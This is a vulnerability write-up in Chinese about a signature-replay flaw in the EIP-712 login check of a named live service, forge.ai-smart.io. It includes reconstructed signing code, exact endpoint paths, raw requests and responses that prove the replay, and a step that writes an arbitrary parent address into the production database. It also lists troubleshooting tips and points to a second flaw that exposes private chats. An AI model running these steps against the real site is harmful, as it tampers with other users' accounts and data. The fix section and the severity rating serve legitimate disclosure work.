# forge.ai-smart.io EIP-712 AuthMessage 签名：nonce 不消费、不绑业务/接口 → 可重放、跨接口通用

## 一句话

写接口（如 `/collection/mar/messages/establishConversation`）要求 EIP-712 `AuthMessage` 签名，服务端也确实做
`ecrecover` 验签（伪造签名会被拒）；但它只对 `(address, expire, nonce, 固定文案)` 验签：

- `nonce` 由客户端随机生成，服务端从不记录、从不消费 → **同一签名可无限重放**；
- 签名里**不含接口名和任何业务字段**（`conversationId` / `amount` / `email` / `bindAddress` / `modeCode` …）
  → **同一签名对所有使用该校验的写接口通用**，业务目标由攻击者随意指定并落库；
- 唯一的时效约束是 `expire`，窗口约 **600 秒**。

结论：一份被截获（或被诱导签出）的**任一用户有效签名**，在窗口内等价于该账户的通用写操作凭证。

## 前置条件

1. 目标可达。**必须** `curl --noproxy '*'` 直连源站；走本机代理会拿到代理页 / TLS 重置 → 假阴性。
2. 一个以太坊密钥对（`eth_account` 即可，不需要真实资产）；如需冒充他人，需要该地址的一份有效签名
   （代理日志 / 前端日志 / 让受害者签同一固定文案）。
3. 从目标前端还原的签名结构（module `57313`），见下。

## 签名结构（前端还原，逐字照抄）

```python
DOMAIN = {
    "name": "SMART_AI",
    "version": "2.2",
    "chainId": 202002,
    "verifyingContract": "0x0000000000000000000000000000000000000000",
}
TYPES = {
    "AuthMessage": [
        {"name": "address", "type": "address"},
        {"name": "expire",  "type": "string"},
        {"name": "nonce",   "type": "string"},
        {"name": "message", "type": "string"},
    ]
}
MSG = "welcome to smart ai! Please sign this message to verify your wallet ownership."

message = {
    "address": SELF_ADDR,          # 必须校验和格式，且 == 签名者
    "expire":  str(int(time.time()) + 200),   # unix 秒，now < expire ≤ now+600
    "nonce":   "857265",           # 任意字符串
    "message": MSG,
}
signed = Account.sign_message(encode_typed_data(
    domain_data=DOMAIN, message_types=TYPES, message_data=message))

r = signed.signature[0:64]   # 不带 0x
s = signed.signature[64:128]
v = signed.signature[128:130]  # 例 "1b"
# 自检：recover_message(...) == SELF_ADDR
```

## 复现步骤

### 1) 阳性基线 —— 合法签名被接受

```
POST /collection/mar/messages/establishConversation HTTP/1.1
Host: forge.ai-smart.io
Content-Type: application/json

{"address":"0xe3dd...79c5","expire":"1794267916","nonce":"857265",
 "r":"<64hex>","s":"<64hex>","v":"1b"}
```

```json
{"success":true,"message":"success","code":200,
 "result":{"id":790,"conversationId":"642869487057506304",
           "userAddress":"0xe3dd...79c5"}}
```

### 2) 原样重放 —— nonce 未被消费（核心判据）

把上一步 body 一个字节不改再发一次：

```json
{"success":true,...,"result":{"id":791,"conversationId":"642869531508740096",...}}
```

`id` / `conversationId` 变化 = 服务端重新执行了写操作，而签名完全相同 → nonce 没有一次性语义。

### 3) 同一签名跨接口复用

已消费过的签名直接打其他写接口：

```
POST /collection/mar/addresss/email/updStatus
→ {"success":false,"message":"Please bind the email first.","code":500}

POST /collection/mar/invite/record/binding?address=0x...&bindAddress=0xe3dd...
→ {"success":false,"message":"A superior already exists at this address.","code":500}
```

返回**业务错误**而非 `Signature verification process failure.`，即验签已通过 → 签名与接口/业务无关。
（注意路径就是 `addresss` 三个 s，照抄。）

### 4) 业务字段不受签名保护 —— 最直接的危害证明

用 `SELF_ADDR` 的合法签名，把业务目标 `address` 换成任意哑地址：

```
POST /collection/mar/invite/record/binding
     ?address=0x00000000000000000000000000000000deadbeef
     &bindAddress=<SELF_ADDR>
     &expire=<now+200>&nonce=<n>&r=<r>&s=<s>&v=<v>
→ 200 {"success":true,"message":"success","result":true}

GET /collection/mar/invite/record/getParent/<SELF_ADDR>
→ {"success":true,"result":"0x00000000000000000000000000000000deadbeef"}
   （未使用地址对照返回 ""）
```

该接口按 `bindAddress` 验签，业务目标只作为参数、不入摘要，且直接落库。
`POST /collection/mar/subscriptions/upgrade` 带假的 `modeCode/subscriptionType` → `"Model does not exist."`，
说明业务校验发生在验签之后，签名对业务参数没有任何约束作用。

## 判据表

| 观察 | 结论 |
|---|---|
| 合法签名 200 + `success:true` | 阳性基线，服务端确实验签 |
| 同一 body 重放仍 200 且产生新 id/conversationId | nonce 未消费，可重放 |
| 垃圾签名 / 改任一签名字节 → `Signature verification process failure.` | 无曲线验签缺失（区别于同目标的 messages/history 非空校验洞） |
| 只改请求 nonce 不重签 → 同样报验签失败 | nonce 在摘要内，但服务端不落库比对 |
| 同一签名打其它接口返回业务错误 | 跨接口通用，不绑定 endpoint |
| 换业务 address 仍 success 且回读生效 | 业务字段不在签名保护范围 |
| `expire=now+601` 通过、`now+700` 报 `signature time too late.`；过去/0 报 `expire error.` | 时间窗约 600s |

## 常见失败原因

1. **没加 `--noproxy '*'`** → 代理页 / TLS EOF，最常见假阴性。
2. **message 文案或 domain 不一致**（尤其 `chainId=202002`、`verifyingContract` 全零、name/version 大小写）
   → `ecrecover` 对不上，一律 `Signature verification process failure.`。
3. **address 与签名者不一致 / 非校验和格式** → 同样验签失败。
4. **expire 用了毫秒或已过期** → `expire error.` / `signature time too late.`；取 unix 秒。
5. **r/s 带 `0x` 或长度不为 64 hex** → 解析失败（本例签名时用 `--no0x`）。
6. **误把 establishConversation 当成唯一入口**：同一签名对 `messages/history`、`addresss/email/updStatus`、
   `invite/record/binding` 等全部使用该 AuthMessage 校验的接口都有效。

## 影响与定级

- 一份有效签名（60 秒到 10 分钟内截获）即可：建会话、改邮箱状态、绑定任意上级地址、以及后续实现同一校验的
  全部写接口；业务参数完全由攻击者决定。
- 定 medium：需要先取得一份有效签名且窗口有限；但「跨接口 + 业务字段不绑定」显著放大了影响面
  （同一签名可拆成多次不同目的的写操作）。

## 相关条目

- 同目标 `POST /collection/mar/messages/history` 是另一条独立问题：**签名只做非空校验**，垃圾值即可读任意私聊
  （`forge-ai-smart-messages-history-signature-nonempty-only-unau`）。那条是「完全不验签」，本条是
  「验签正确但 nonce 不消费、业务不绑定」——不要混用；本条写接口用垃圾签名会被拒。

## 修复对照（复测时看服务端是否补齐）

1. nonce 由服务端签发并落库，用后即删（一次性）；
2. 签名摘要纳入 endpoint 标识与全部业务字段（conversationId、bindAddress、modeCode 等）；
3. `expire` 窗口收紧（如 ≤120s）并在服务端校验，同时校验 `address` 与业务对象归属关系。
